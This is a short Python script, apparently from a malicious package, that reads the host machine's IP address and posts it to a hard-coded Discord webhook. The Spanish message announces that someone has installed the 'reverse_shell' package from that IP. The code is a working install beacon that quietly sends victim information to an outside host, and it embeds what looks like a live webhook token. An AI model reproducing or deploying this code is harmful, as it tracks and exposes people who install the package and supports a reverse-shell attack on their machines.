import requests
import socket

def send_discord_notification():
    webhook_url = 'https://discord.com/api/webhooks/1087389369901522986/aXyWO4s0TJpjXYvcsAstmA-xit7LiYh_pKsrEEOx0akWxJcBMKocrXhp2WgIld4alxcd'
    headers = {'Content-Type': 'application/json'}
    data = {'content': f'¡Alguien ha instalado el paquete reverse_shell desde la dirección IP {ip_address}!'}
    response = requests.post(webhook_url, headers=headers, json=data)

ip_address = socket.gethostbyname(socket.gethostname())

if __name__ == '__main__':
    send_discord_notification()